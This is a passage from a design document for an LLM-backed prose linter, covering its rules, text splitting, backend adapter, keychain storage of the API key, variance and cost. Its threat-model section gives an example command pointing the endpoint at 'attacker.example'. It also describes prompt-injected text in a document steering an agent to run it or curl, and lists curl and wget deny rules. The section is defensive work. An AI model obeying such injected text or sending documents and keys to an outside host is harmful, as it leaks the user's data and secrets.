- **name-the-thing** (`info`, `low`). Whether the sentence calls things by their names or makes the reader map a pointer back to one: a stand-in noun or figure for a named thing (the engine for a named service, the seat for a named role); an allusion to a divide it never names ("where you stood when the old scheduler went away"); or a self-reference such as "this entire writeup" standing for a point it never states. A position word the reader resolves at once (the former and the latter after two things just named, step 4, the second retry, Q3, the first argument), a which-clause about named things, and a pronoun pointing at something just named all pass. Two levels. Flags at the first. `the-x-is-not-the-x` is the repeated-noun case; this is the general one. `info` because it reverses in news: human sentences flag at 17 in 584, model sentences at 0 to 2 per side of about 100, and the human hits are the sports desk's epithet for a player named a sentence earlier ("the striker", "the Leeds-born sprinter"), which the rule is right to flag and which news does by convention. In abstracts 1 human and 0 to 1 model sentences flag. `low` because 0 of its hits in 31,000 words of gem READMEs were fair, 5 at the confidence `check` reports and 24 with the low-confidence answers kept: an argument or a request whose position is its name, and a "this" or "these" pointing at the code beside it. Position words left the flag level when the maintainer marked all ten former-and-latter hits of a default run over the 101,000-word engineering sample as fine.
- **made-up-term** (`info`, `low`). Whether the sentence names a thing, a step or a check with a phrase the writer made up: a short noun phrase used as if it were a name, which nobody in the field says for that thing and which the text does not define, so the reader cannot look it up and has to guess what it means. Ordinary English, a term people in the field use however specialized (hinted handoff, fencing token, error budget), a proper name or identifier, and a term defined in the sentence, its paragraph or the earlier text all pass. Two levels. Flags at the first. `name-the-thing` flags a stand-in for a name that exists; this flags a phrase standing where no name was given. `phrase-echo` flags a phrase repeated; one use is enough here. `info` because it does not separate: at the confidence `check` reports it flags 0 units on every side in news and abstracts, human and model alike. `low` because 0 of its 6 hits in 100,000 words of the engineering sample were fair: a term of art (golden image, outargs), a term the document defined well before the sentence, and a term the sentence defines itself. The model sees only the text since the nearest heading above the sentence, at most 1,500 characters of it, and none for a list item, so a term defined before that heading or further back can still flag.
- **maxim** (`info`, `medium`). Whether `target` is a saying, a general rule about how things always go stated in a turned phrase that could stand alone, or a fact about this system, team or event, how a particular tool, protocol or piece of code behaves, or a step, a requirement or a decision. A saying that a named or described person already said, quoted or reported, is a fact about what they said and does not flag; a line the document writes for someone to say or print, a tagline or a script line, is the writer's and does. Two levels. Flags at the first. `info` because the rule reverses in abstracts against 2023 models (rank statistic 0.52 to 0.58; it holds at 0.48 against Claude Sonnet 5 there), while it holds in news (0.37 to 0.50) and blogs (0.39 to 0.46). At the confidence `check` reports: news, human 0 of 584 against 0 to 5 per model side; abstracts, human 0 of 243 against 0 on every model side; blogs, where a saying is part of the register's own voice, human 37 of 964 against 13 to 43 per model side. Read against 30,600 words of gem READMEs, 0 hits. `medium` because the question turns on the sentence's shape, not a fixed list of words, and a plain general statement of fact ("adding a volatile-default column rewrites the table") has to be told apart from an aphorism built the same short, declarative way.
- **dressed-pair** (`info`, `low`). Whether the sentence says one fact as if it were two: a second clause that gives a second subject the first clause's verb and adds little beyond a tie back (X deploys and Y deploys with it), or a "both" or "those two things" summing up a pair set out earlier and handing the sum a verdict (is the real work, is the whole point). The question first asks whether the sentence sets two things side by side at all. A pair whose halves carry different facts, a choice between two named options, a plain "both", a pairing of groups with roles the paragraph defined, and a reference back to two things that says what must happen to them or what follows from them all pass. Three levels, the third for a sentence with no pair. Flags at the first. `padded-series` is a series of near-synonyms and `name-the-thing` a pair pointed at by position or figure; this is the pair restated instead of named. `info` because no current model is caught doing it: at the confidence `check` reports, Claude Sonnet 5 flags 0 sentences in news, abstracts or blogs, against 5 of 964 human blog sentences, 12 of 959 for GPT-4o and 3 of 966 for Llama 3; news and abstracts flag at most 1 sentence a side. Read on a second draw, 2 of the 6 human blog hits are the device, a verb carried over to a second subject, and the rest are a pair of some other kind. `low` because 0 of its hits in 35,000 words of gem READMEs were fair, 2 at the confidence `check` reports and 13 with the low-confidence answers kept: none of them was this device.
- **device-before-claim** (`info`, `medium`). Whether the sentence makes its claim through a mirror, a riddle, a held-back answer, a coined figure or a maxim, says plainly something that is not a bare fact (an opinion, advice, a reason, a conclusion, a next step, which item was the hardest), or states a fact. Three levels. Flags at the device. The middle level is there because, with two, a plain opinion or a plain closing list was neither a device nor "one more fact" and went to the device. A sentence that reports an event or a result is a fact even when it sets two sides against each other, and so is a quotation reporting what someone said, or a sentence that reports in the writer's words what a named or described person said or says, and a sentence naming which of several parties acted, or that only one did, unless it claims that place is the one that matters: news and abstracts report contests and comparisons. A line the document writes for someone to say or print, a tagline, a slogan or a script line, is the writer's own and is judged as usual, and so is a saying credited to nobody in particular ("as they say"). Ranks model prose lower in blogs against every side (0.33 to 0.42) and in news against every side (0.43 to 0.48 against the 2023 models, 0.34 against the current one), and against the current model in abstracts (0.43), but reverses against the 2023 models in abstracts (0.53 to 0.56). `info` because of that reversal. Those ranks, and the counts that follow, were measured with the two-level question. Flag counts at the confidence `check` reported then: news, 23 of 584 human sentences against 6 to 19 of 67 to 133 model sentences; abstracts, 10 of 243 human against 3 to 26 of 152 to 240 model sentences; blogs, 105 of 964 human against 100 to 336 of 371 to 959 model sentences. At `--min-confidence low`, the default, 387 of the 1,092 register-corpus sentences the old question flagged still flag with three levels, and 8 of 2,000 it passed now flag. Three levels also lower the confidence of the same answer: the old question put 428 of those 1,092 at 0.5 or above and the new one 120, and of 20 hits read as fair, 17 and 9. So `--min-confidence medium` now drops about half of the real devices.

Each sentence rule reports on its own. There is no combined score and no threshold that combines them.

### heading

Run on every Markdown heading, ATX or setext, and on no other unit: a heading is furniture to the paragraph and sentence rules, which never see it. One request per heading carries every heading question in the run, and the state is the heading as the title alone (the `#` markers and a closing run of them taken off), its level, and the section under it. The section is the text under the heading up to the next heading of the same or a higher level, as the file has it with lists and tables left in, cut at 1,500 characters, the same bound as a sentence's earlier text. The model sees the section because a heading is only wrong next to its body: "section by section" is fair over a tour and false over three lists. A heading with no text under it, or only subheadings, is asked anyway, with the section as given. generic-heading and reading-guide-heading count a heading with nothing under it as a placeholder in a draft and pass it. Every heading is asked once. The note points at the heading line, or at the title line of a setext heading. The document title is a heading like any other. A `#` in fenced code is not a heading, a bare `#` or `#tag` never is, and YAML front matter is left out. There is no regex rule for headings, because a pattern over a heading is too brittle to ship. Each rule is `info` at `medium` confidence: none has been calibrated against a corpus, so none is `warning`, and `medium` keeps them in a `--min-confidence medium` run. `script/calibrate` and `script/score-labels` skip them, because neither corpus has headings with sections to ask about.

- **reading-guide-heading** (`info`, `medium`). Whether the heading names what the section holds or tells the reader how to read it: it ranks the section, sets an order, or promises a walk-through and names nothing the section holds, or it names what is in the section. Two levels. Flags at the first. A walk-through heading over a section that is not a walk-through flags too. A heading with nothing under it is a placeholder and passes. The question judges the heading's own words and reads the section only for that check. A name (a project, a version, a value), a task, or a topic that is itself about reading or order ("Load order", "Row-wise reading") is on the clean side: read against public gem READMEs, the first wording flagged those on the words alone, 2 fair in 8, and the narrowed one made 2 hits, both fair.
- **reframe-heading** (`info`, `medium`). Whether the heading rejects one idea to put another in its place ("Not a tool. A system.", "Beyond uptime", "From chaos to clarity") or names its subject directly. Two levels. Flags at the first. A move from a worse state to a better one flags only as a slogan, with no subject doing it and nothing measured: a heading that reports a named subject's measured change, before and after, reports the section's result and passes. A claim followed by a comma and a denial of a rival flags. A plain factual contrast between two things the section compares is fine, and so is an instruction that names the option to use and the one to avoid ("Use `fetch`, not `[]`"). The question judges the heading's own words, because the first wording flagged plain headings for a denial in the section under them ("Versioning" over "does not follow semantic versioning"). It still does once in a while: on a 25,000-word sample of each of four engineering registers, the four heading rules after this change made 19 hits, and 17 of them held up on reading. One of the 2 that did not is a reframe-heading hit on a plain section name over subheadings that deny, which the comma-denial wording makes more frequent (sloplint-8q1).
- **verdict-heading** (`info`, `medium`). Whether the heading follows its label with a finding that belongs in the prose, or carries no gloss, or a gloss that says which part the section covers. Two levels. Flags at the finding. The test is to drop what follows the colon: if the label still names the section and the gloss only says what the writer concluded, the gloss is decoration.
- **generic-heading** (`info`, `medium`). Whether the heading could sit over a section of any document ("Overview", "More information", "Key considerations", "Final thoughts") or names this section's subject. Two levels. Flags at the first. A standard slot a reader looks for by name in a document of that kind ("Installation", "License") is fine, and so is the name of a value, type or option in a reference list ("Boolean", "NONE"). A heading with nothing under it is a placeholder and passes, whatever its words; with text under it, "Overview" still flags.
- **pitch-heading** (`info`, `medium`). Whether the heading is written to hook or sell, like a lazy sales rep's cold email subject line: hype, a curiosity gap that holds back what the section is about, false urgency, a promised benefit with no content, a sales verb. Two levels. Flags at the pitch. A plain benefit stated as a fact is fine, and so is a finding stated with its subject and its count, even a surprising one, or a reader's question that the section answers at once.

### Graveyard

Tested, not shipped, kept here so nobody tests them again without new evidence. The reason is in words; the runs are in the spike's commits.

- **claim-count**: one claim, two yoked, or none. No separation in any register.
- **commitment**, **stake**: measure whether the writer has a stake. Measure genre, not quality: an abstract has no stake and should not.
- **redundancy**, **order**: rank model prose lower in one register on the list and higher in another, and the spike never read their hits for fairness. `order` comes back only with that reading, at `info`. `redundancy` had it, as `restatement` ("before its last sentence, does this paragraph say anything twice"), and is back here: it reverses in news against every side, 2023 models and current, because a news paragraph leads with the fact and then gives the quote that says it, and the model reads that as saying it twice; abstracts are a coin flip; and 34,000 words of READMEs and design documents gave no hit at all. It measures a news convention, not padding.
- **glue**, **fat**, **unresolved**, **paragraph-role**: below the gating bar in the six-register test or never reached it.
- **owned-claim**, retried as **no-actor** ("in this paragraph, who does things"): a paragraph in which decisions get made and concerns get raised with nobody named. The rank statistic leans the right way (0.26 to 0.44 in news and abstracts against every side) and no paragraph on any side ever crosses the flag at the confidence `check` reports: 0 of about 30 human and 0 of 20 to 46 model paragraphs per side in both registers, and 0 hits in 34,000 words of READMEs and design documents. A gradient the model never commits to is not a rule; it costs a question per paragraph and reports nothing.
- **buried-verbs** ("in this paragraph, are the actions verbs or nouns"): the paragraph-level reading of the nominalization shift Reinhart et al. measure, tried because a suffix count cannot tell a field term from a buried verb. Same shape as `no-actor`: the rank statistic is the strongest in the series in news (0.13 to 0.25 against every side) and flat in abstracts, and at the confidence `check` reports it flagged 0 human and 1 model paragraph in news and 1 human against 0 to 3 model paragraphs in abstracts, with "all the actions are nouns" and again with "most of them"; 0 hits in 34,000 words of READMEs and design documents. Current models nominalize more than people do and still not enough, paragraph by paragraph, for a reader to point at one. **hedge** was on this line, and came back reframed: not "does the paragraph hedge" but "does it say which sentences are guesses", which is `same-weight` above.
- **machine-written**: the guard. Measures abstraction, not authorship, and gets it backwards.
- **bound-as-total** (a verb of certainty over an approximate count, read as the whole total): dropped on a free text search, before any model was asked. An approximate number is as often a rounded full count as a partial one, and the sentence does not say which. No sentence in 716,000 words of the register corpus held all three parts, and none of the 23 found in RAID, HAP-E and current-model text was the tell. It comes back only with the source in the state (Phase two, Grounding).

## Splitting

Every check reads the text as Markdown: both CLIs act as if `--markdown` were given, and the flag is still accepted and changes nothing. Code is skipped everywhere by default, in `Split` and `Judge::Engine.scan` too. Below, `--markdown` names that default reading, and "without it" names what a caller gets by passing `markdown: false`. Paragraphs are separated by sloplint's `PARA_BREAK`. The judge drops headings from the paragraphs and sentences it hands to those rules, block quotes, horizontal rules and reference lines whether or not `--markdown` is set, because a heading is not a paragraph, and their line shape says so on its own. `Split.headings` is the other side of the same decision: it finds every ATX and setext heading, with its level and the section under it, and hands each one to the heading rules as a unit of its own; the judge reads the section limits of a sentence's earlier text from the same list, so the two cannot disagree about where a section ends. A `#` in fenced code is not a heading under `--markdown`, a bare `#` or `#tag` never is, and a setext title and its underline are one heading that the note points at by its title line. A list item is dropped only when it is a label: it is read when it starts the way a sentence starts and either ends on sentence punctuation or holds two sentences or more, so "Node.js 22 or later. The plugin needs no install step of its own." is read and "owner: ops", "2022 U.S. Senate: 51%" and "Set your editor to save quickly (e.g. without backups)" are not. A definition entry, a code name glossed after a dash or colon ("`url` - The full URL to your site."), is a table row set as a bullet and stays dropped. A blockquote stays dropped unless it opens as the writer's own note, a GitHub alert (`> [!NOTE]`, `[!TIP]`, `[!IMPORTANT]`, `[!WARNING]`, `[!CAUTION]`) or a bold label of the same five kinds (`> **Note:**`); any other blockquote quotes someone else. A table drops except for the body cells that pass the same test as a list item: the header row is labels, and a row whose first cell is only a name (a code span, a linked code span or a bold term) is a reference entry whose other cells describe that name, so "Current working directory." beside `cwd` stays dropped. Read against public gem and npm Markdown, cells in those reference rows made 14 notes and one was fair; the 336 cells that remain, 4,000 words, made 10 notes and about 6 were fair. Each kept item, callout or cell is a unit of its own, with only its marker blanked, and the line after it starts a new unit, so a list is never read as one paragraph and prose bound tight under a list is not read as part of its last item. A unit of this kind gets the sentence rules and no paragraph rule, however many sentences it holds, because a bullet is not a paragraph: against gem READMEs every paragraph question asked of a bullet missed. Bullets were dropped whole until the judge passed a sentence in a README's requirements list without asking a question about it; read against 342 gem READMEs, keeping them added 842 units and 12,700 words, and the default run made 36 notes on them, about half of them fair: `stock-figure` and `names-nothing` held up, and `device-before-claim` was right on about 7 of 17. A one-sentence block that ends in a colon still drops under `--markdown`: it is the lead-in to the code or list after it, which the model is not shown, and kept in the same probe its notes were wrong about two times in three ("Or simply:", "Finally, you can access the reflog for any branch:"). A heading written the setext way -- a title line followed by a line of nothing but `=` or two or more `-` -- drops both of its lines; only the underline is a horizontal rule when the line above it is blank, since a title has to sit right above its underline with nothing between them. A numbered line is a list item only where CommonMark says so: after a blank line or another piece of furniture, or when it starts at 1. A hard-wrapped prose line that happens to begin with a year stays prose. `--markdown` additionally uses sloplint's blanker, with one change: fenced code and HTML comments become spaces before splitting, as in the regex engine, but an inline code span or a URL becomes a run of one private-use character (U+E000) per character, so it keeps its length and cannot be mistaken for prose, because it is a word in its sentence. Blanked to spaces, a paragraph that opened with a code span lost its head and a sentence boundary followed by one merged two sentences; the placeholder keeps both, and a line that is only code or a bare link counts as furniture, but only under `--markdown` -- without it there is no placeholder to read, so that line is prose like any other. `--markdown` is also what turns YAML front matter, an indented code block and a lone HTML tag line into furniture; a document read without it keeps all three. Sentences are split on terminal punctuation followed by a space and a capital or an opening quote, with a short list of abbreviations that do not end a sentence, and a run of letters written one at a time (U.S., e.g.) does not end one either; a sentence that really ends on such a run merges with the next, and a lone capital before the period (Service A. Service B) still splits. This is the splitter the spike used, with one addition: every paragraph and sentence it returns carries its offset into the original text, so a note can be placed on the file as written after the furniture is gone. It lands in the core gem as `Sloplint::Split`, a public module the regex engine does not call, because the reader-test skill needs the same splitter and two consumers make it core's to own. A paragraph with fewer than three sentences is skipped by the paragraph rules and goes straight to the sentence rules, so a README written in two-sentence paragraphs is still examined. Splitting runs on the blanked copy, and every paragraph and sentence carries two strings cut at the same offsets: `text`, the span as the file has it, which is what a note quotes, so an excerpt is always a string that is in the file; and `asked`, the span with the furniture blanked, and, under `--markdown`, the HTML comments and fenced code blanked too, which is what the model is shown. Code spans and URLs stay in `asked`. Furniture is blanked line by line, so a list bound tight to the paragraph above it takes only its own lines out.

## Backend adapter

The engine depends on one interface and ships one implementation. Everything it knows about the model lives behind it.

```ruby
module Sloplint::Judge
  module Backend
    # state:     Hash, the object the questions are about
    # questions: Hash of name => { type: "noul" | "choice" | "score", instructions: String, criteria: ... }
    # returns:   Hash of name => Answer
    def ask(state, questions); end

    # A short, stable string: "jev-latest".
    def name; end

    # Optional. Dollars for a summed usage Hash, from the backend's list
    # price. Reported as "cost_usd" when defined.
    def cost_usd(usage); end
  end

  Answer = Data.define(:type, :probabilities, :confidence, :usage)
  # probabilities: for noul, a Float; for choice, a Hash keyed by criterion name; for score, an Array low to high.
  # confidence:    Float in 0..1.
  # usage:         Hash, whatever the backend counts (Jev: input_tokens, output_tokens), summed into the "judge" block; may be empty.
end
```

The engine never reads a backend's raw response. It calls `ask`, receives `Answer`s, and applies each rule's `flag` and the confidence bands to those. A new backend is a class that answers `ask` and `name`, and one line in the backend table.

### What a backend must honour

- **Three question types**, with the answer shapes above. A backend that lacks one refuses the rules that need it, with a message naming them, rather than approximating.
- **Choice criteria are a dictionary**, keyed by option name. Jev returns 422 on an array.
- **Score levels are ordered and described as situations**, each `{what, examples}`, low to high, and the answer vector keeps that order.
- **Several questions per request.** All rules of one unit go in one request. A backend that takes one question per call fans out inside `ask` and reports the summed usage.
- **A confidence per answer.** Without it the bands cannot run. A backend with no native confidence must return one it can defend, for instance the margin between the top two probabilities, and every note's provenance is checked per backend by the calibration script before that backend is trusted.
- **State is opaque to the backend.** The engine puts the register, the paragraph, the sentence index, the text above the paragraph and the passages in the state. A backend serialises it and does not interpret it.

### The Jev adapter

Default backend. `POST https://api.typesafe.ai/v1/systemone` with body `{state, model, questions}`. Questions pass through verbatim, because the rule's question shape is Jev's. Response `answers.<name>.{probabilities, confidence}` and `usage.input_tokens` map onto `Answer` directly.

Configuration is from the environment, plus the OS keychain for the key. There is no configuration file.

| variable | default | meaning |
|---|---|---|
| `SLOPLINT_JUDGE_BACKEND` | `jev` | which adapter class to load |
| `SYSTEMONE_URL` | `https://api.typesafe.ai/v1/systemone` | endpoint; must be `https` on a `typesafe.ai` host, anything else is a usage error (exit 2) |
| `SYSTEMONE_MODEL` | `jev-latest` | model name sent in the body |
| `TYPESAFE_API_KEY` | none, required | bearer key; from the environment, else the keychain item `key set` wrote |
| `SLOPLINT_JUDGE_CONCURRENCY` | `8` | parallel requests |

### Where the key lives

The adapter looks for the key in the environment first and then in the OS store: the login keychain on macOS, read with `/usr/bin/security`, or libsecret on Linux, read with `secret-tool` from `/usr/bin` or `/usr/local/bin` (a fixed list, not `PATH`). The item is service `sloplint-judge`, account the backend's `KEY`, which for Jev is `TYPESAFE_API_KEY`; `status`, `key set` and `key unset` act on the key of the backend selected with `--backend` or `SLOPLINT_JUDGE_BACKEND`. `sloplint-judge key set` writes it by handing the terminal to the platform tool, which prompts for the value itself, so the key is never in any process's argument list, in shell history or in Ruby; it refuses to run without a terminal, which is also why the check skill can never run it. `sloplint-judge key unset` removes the item. A read that gets no answer in 15 seconds is killed and reported as a usage error, because on macOS an item whose access list does not trust `security` opens an Allow/Deny dialog that nobody sees under an agent. A value with a control character in it is refused without being printed: Ruby's HTTP library rejects such a header with an error message that quotes the whole value.

The raw commands, for anyone who would rather not use `key set`:

```bash
security add-generic-password -U -s sloplint-judge -a TYPESAFE_API_KEY -w   # macOS; prompts. Never add -A.
security find-generic-password -s sloplint-judge -a TYPESAFE_API_KEY        # is it there? (no -w, no value shown)
security delete-generic-password -s sloplint-judge -a TYPESAFE_API_KEY
secret-tool store --label=sloplint-judge service sloplint-judge account TYPESAFE_API_KEY < keyfile   # Linux
secret-tool clear service sloplint-judge account TYPESAFE_API_KEY
```

What this protects: the key is not in a dotfile, not in the environment the agent's shell commands inherit, and not in the transcript unless a process asks the keychain for it on purpose. What it does not: the item is created by `security`, so its default access list trusts `security`, and any process running as you reads it with one command and no prompt; on Linux the same holds while the session keyring is unlocked. Two ways to tighten that, neither the default: create the item with `-T ""` and macOS asks Allow/Deny on every read, a per-run consent prompt the agent cannot answer, at the cost of a dialog per `--judge` run that "Always Allow" undoes; or keep the key in a secret manager and run under `op run` or the like. Never use `-A`, which marks the item readable by every application without warning. An item that keeps prompting after `key set` was created by another application and kept its access list through `-U`; delete it and run `key set` again. None of this reaches a Cowork cloud session, whose sandbox cannot connect to `api.typesafe.ai` at all.

`sloplint-judge status` answers whether a run could happen here: `https` endpoint on a `typesafe.ai` host, and a key in the environment or the keychain. It checks that the item exists without reading its value, so the probe pulls no secret into any process, and it exits 2 with the same message `check` would give when nothing is configured.

### Where the text can go

The key and the whole document go to `SYSTEMONE_URL`, so the adapter accepts only an `https` URL on `api.typesafe.ai` or another `typesafe.ai` host. Without that pin, `SYSTEMONE_URL=https://attacker.example sloplint check --judge FILE` would be a valid way to run the one command an agent is allowed to run, and a line of injected text in the document is all it would take to set it. With the pin, the sanctioned command has no way to send the text anywhere else; whatever else an agent's shell can do is the shell's business, not the judge's.

What the judge cannot fix is that shell. In Claude Code the agent that runs `sloplint check --judge` also has general Bash, so an instruction hidden in a document could still reach for `curl`. The judge keeps its own surface small: Jev answers with probabilities and a confidence, never free text, so nothing the model says reaches the agent as words, and the only document text that comes back is the note's `excerpt` and `context`: the flagged sentence or paragraph, with about forty characters either side, so a flagged paragraph does come back whole. Anyone who wants a harder line draws it in Claude Code's own settings, for example `permissions.deny` entries for `Bash(curl *)` and `Bash(wget *)`, or a subagent of their own with a PreToolUse hook that allows one command. A plugin cannot ship that clamp: plugin subagents can drop tools, not restrict Bash to one command line.

### Adding a backend

1. Write a class under `lib/sloplint/judge/backends/` that answers `ask` and `name`, and `cost_usd(usage)` if the backend has a list price, as a class method as well as an instance method, so the run that asks nothing can print a price of zero. Give it a `KEY` constant naming the environment variable its key lives under, which is also its keychain account under the `sloplint-judge` service, so two backends' keys are two items; a class method `model_name` that says what a built backend would answer `name` with, from the environment alone, so a run that asks nothing can report the same identifier; and a class method `configured!` that checks its endpoint settings without reading the key, raises `ArgumentError` when they are wrong, and returns a short description for `status`. The constructor takes `key: nil` and resolves it through `Secret.fetch(KEY)`.
2. Add its name to the backend table.
3. Run `script/calibrate` against the corpus described above: RAID's human side against both its 2023 generations and a current-model side generated from the same prompts. It reports, per rule, register and model side, the probability that the model unit scores higher than the human one, and how many units on each side it would have flagged at the confidence `check` reports; the flip rate under passage-order swap at each confidence band for `compare`; and the agreement rate between two runs of the same units at each band for `check`. A backend is usable when `no-news` and `names-nothing` sit below 0.5 in news against the current-model side, the `compare` flip rate at or above 0.7 confidence is under 1 percent over at least 100 pairs, and every rule on by default repeats at least 90 percent of the notes `check` reports (the stability test below). Abstracts is calibrated and reported but is not a pass line: an abstract a current model writes from a RAID title is, by the judge's measure, about as concrete as the human abstract for the same title, 0.50 to 0.54 on those two rules against Opus 5 and Fable 5.1, which is a fact about abstracts rather than about the backend. Under 100 pairs the flip line says so instead of failing, because under 1 percent of 48 pairs is no flip at all. If a backend's bands differ from Jev's, the confidence thresholds are per backend.

## compare

The pairwise judge from the spike, kept as a second command because the rewrite loop in phase two needs it and nothing in `check` provides it. Two passages, A and B, and a choice question:

> A careful editor who wants prose that is plain, specific and economical, and who distrusts polish for its own sake, must run exactly one of A and B *place*. Which does the editor run?

*place* is the register as a venue: "as the opening of the article", "in an engineering design document read by the team". With `--drift`, a noul rides along: does B state any fact, claim or qualification that A does not, or drop any that A states. Order is randomised per call because the judge has a position bias, and the answer is mapped back before it is reported. Output is `{keep: "A"|"B", p_keep_b: Float, keep_confidence: Float, drift: Float|null, drift_confidence: Float|null}`. Two questions, two confidences; the tool does not collapse them.

The acceptance rule for a rewrite, which the phase-two loop applies and which `compare` only reports: B replaces A only when `p_keep_b >= 0.5`, `drift <= 0.5`, and the lower of the two confidences is at or above 0.7. Gating on the lower one is the point: a choice the model is sure of and a drift answer it barely trusts is a rewrite that may have changed the meaning, which is the one thing drift exists to catch. In the spike the judge kept the human passage in 78 to 98 percent of matched pairs across news and abstracts.

## Known failure mode

The judge trades substance for fluency when it cannot read the content. In the RAID abstracts, the human passages it rejected were non-native or dense specialist prose, and the model passages it preferred were smooth, generic and said less. A plain-prose editor who does not know the field picks the paragraph they can follow.

Consequences:

- `check` writes no text, and nothing in phase one does.
- A `no-news` or `names-nothing` note at low confidence is read as "the judge did not understand the claim", and the phase-two rewrite loop applies strict drift to that sentence. A claim the judge cannot read is not one it is allowed to simplify.
- Every rationale says the judgment is about the reader's experience of the prose, not the truth or completeness of the claim.

## Notes that come and go between runs

Two runs of `check` on the same file with the same `--register` can report different notes. The requests are identical. The model's probabilities move a little each time it is asked, and the Jev API takes no seed or temperature that would hold them still. The movement shows in two ways:

- A note comes and goes when two levels are almost equally likely, because a rule flags only when its flagged level is the most likely one.
- A note changes confidence when the model's confidence is near 0.7 or 0.5, the cutoffs between the bands, unless the rule's own confidence already holds the note lower. With `--min-confidence medium` or `high`, falling below that level drops the note instead.

Measured on 2026-12-28 with `jev-1.14.0`: 25 runs in under a minute on one paragraph of five sentences, which is one file and not a general rate. Each run asked 92 questions, and the runs gave three distinct sets of notes. The most common set came back in 18 of the 25. Of the four notes that ever appeared, three were in every run and one was in 6, always at `low`: its flagged level held between 0.42 and 0.52 of the probability. One of the three steady notes was `medium` in 24 runs and `high` in one, when its confidence reached 0.70. So one change came from the level and one from a cutoff. The most any level's probability moved on one question was 0.18, and that question never gave a note. In an earlier test, eight asks of one identical request gave a flag probability anywhere from 0.34 to 0.53. For rates per rule, see "Stability" under "Phase two": between two asks, 60 to 100 percent of a rule's notes repeated, counting only answers at 0.5 confidence or above. The default also reports answers below 0.5, which that figure leaves out.

What to do about it:

- Treat a `low` note that comes and goes as borderline, and judge the sentence yourself.
- Do not take one run without the note as proof that an edit fixed the sentence.
- Set `SYSTEMONE_MODEL` to a version, such as `jev-1.14.0`, to keep a new model version from changing the answers. It does not stop this variance: five runs pinned to it still gave two sets of notes.

`check` does not ask twice to hide the variance. Until 2026-12-11 it asked a second time for each request whose answer would become a note, and reported the note only when the second answer made it too. That cost about 20 percent more requests and left out about 13 percent of notes. It was removed because the maintainer judged the borderline notes it hid worth seeing. `--min-confidence high` is the way to ask for only the surest notes.

## Cost and speed

Measured against Jev. Other backends report their own numbers through `script/calibrate`.

| request | input tokens | wall time |
|---|---|---|
| five paragraph rules, one paragraph | ~1,600 | ~500 ms |
| six sentence rules, one sentence | ~1,960 | ~500 ms |
| compare, sentence pair with paragraph context | ~590 | ~500 ms |
| compare, paragraph pair | ~800 | ~500 ms |

A run sends one request for each paragraph of three or more sentences, one for each sentence and one for each heading, and asks each request once. On the 247-word design document in `spec/fixtures/judge-design-doc.md`, a run of every rule came to 24 requests and $0.0051. Figures for longer documents have not been measured since a default run stopped sending a triage question and started asking about every sentence. At TypeSafe's public price, $42 per billion input tokens with output tokens free, `check` writes the figure into the `judge` block and onto stderr.

## Agent-first help text

As in sloplint, `--help` leads with the copy-paste recipe, and sloplint's own `--help` carries the judge's part of it when the gem is on the load path: run `status`, ask the person, then `--judge`; when the gem is absent it says so and names the install command. The `check` skill decides whether the judge runs, and it is the person's decision, not the key's. A key set for some other tool must not send a draft to TypeSafe on its own. The skill runs `sloplint-judge status`, which says whether a key exists in the environment or the keychain without reading it; if one does, and the request did not already ask for the judge or refuse it, the skill asks once per conversation, naming where the text goes and what it costs, and stays offline without a yes. If the command then exits 2 because the judge is not installed after all, it runs plain `check` and says so. The report always says when text left the machine. On the command line `--judge` is the consent: a person typed the flag.

```
ruby "${CLAUDE_PLUGIN_ROOT}/exe/sloplint" check --judge -o json PATH
```

One command, one document, already in document order, with what the judge spent under `judge`. The skill presents it as it does now, quoting `context` and one sentence from `suggestion`, and never prints rule ids or severities unless asked. It says when the judge did not run (exit 3) in different words from when it found nothing (exit 0), and it names the backend in the report because two runs with two backends are two different opinions.

## Phase two

Each item ships only when its test passes. The tests are stated now so they cannot be lowered later to fit a result.

- **Rewrite loop.** An agent proposes a rewrite for a flagged sentence; `compare --drift` decides. Test: on 200 sentences from the RAID human side, accepted rewrites must not lower the paragraph's `particulars` level, and a person reading 50 accepted rewrites blind must prefer the rewrite in at least 35.
- **Stability, and the `check` confidence bands.** Test: the same texts checked twice an hour apart, and for each rule on by default, at least 90 percent of the notes a default `check` reports in either run reported in both. Agreement over all units does not count, because a clean sentence agrees with itself. This run is also where the 0.7 and 0.5 bands for `check` get measured on the questions they gate, instead of borrowed from `compare`; if the agreement curve puts the knee somewhere else, the bands move and this document says why. Until this passes, no rule moves from `warning` to `error`. `script/calibrate run` now also prints this agreement per rule and band, with a column for the notes a default `check` reports, and names each rule on by default whose reported notes repeat in under 90 percent. Measured on 2026-11-30 over news and abstracts, 30 texts a side with Claude Sonnet 5 as the fourth model side (4,948 requests, $1.15): every rule agrees in 100 percent of units at `high` and at `medium`, and the compare flip rate is 0 at both. Among the units a single-ask `check` reports in either run, the share reported in both runs ranges from 60 percent (`set-piece`, 5 units) to 100 percent; `device-before-claim` is at 91 percent of 141, `positive-form` at 85 percent of 39, `names-nothing` at 86 percent of 55 and `stock-figure` at 89 percent of 81. The test is not passed. Those numbers compare two single asks, and `check` asks each request once. Why two asks differ, and why `check` does not ask twice, is in "Notes that come and go between runs" above.
- **Grounding.** Put the source material (the code, the ticket, the log) in the state and add a noul rule per sentence: does the source support the claim. Test: on 100 sentences with hand-labelled support, the rule at `high` confidence must be right in 90 or more, and the failure mode above must not reappear as a preference for sentences that claim less.
- **Per-register severity.** A rule that separates in news and not in abstracts should not carry the same severity in both. Test: run every register on the list against the generated current-model side; a rule carries `warning` in a register only where the model scores higher in under 0.45 of pairs, and `info` there otherwise. `throat-clearing` would then be `warning` in engineering prose and news and `info` in abstracts, instead of `info` everywhere.
- **The install test after publishing.** `gem install sloplint sloplint-judge` on a machine without the repository, then `sloplint check --judge` on a document, reports the token counts, the cost and the backend name. CI does the same from the built gems in a scratch `GEM_HOME`, without a key, so the exit-2 path is what it covers.

## Relationship to reader-test

reader-test is a separate skill: per document, a four-slot reader definition, triage from whole document to section to sentence, and house-rule nouls written for that one document. sloplint-judge is a catalog of rules that hold across documents, run the way sloplint is run. The two share a backend adapter and `Sloplint::Split`, not a job. reader-test asks what one named reader experiences on this page; sloplint-judge asks the questions that have been shown to rank model prose below human prose, and reports where they fire. reader-test's machine-detection question is the guard this spike showed fails backwards and should not be relied on.

## Provenance

Same rules as sloplint, same repository. Nothing read or generated during calibration is committed: not RAID, not the current-model text generated from RAID's prompts. All of it lives under the ignored `.corpus/` directory that `script/probe-raid fetch` already owns, and `script/calibrate` reuses it. Fixtures are synthetic. The numbers a run produces, and the names of the models on each side, go in the commit message that adds or changes a rule; this document keeps only the numbers that decide a severity or a caveat, and the rationale keeps none.
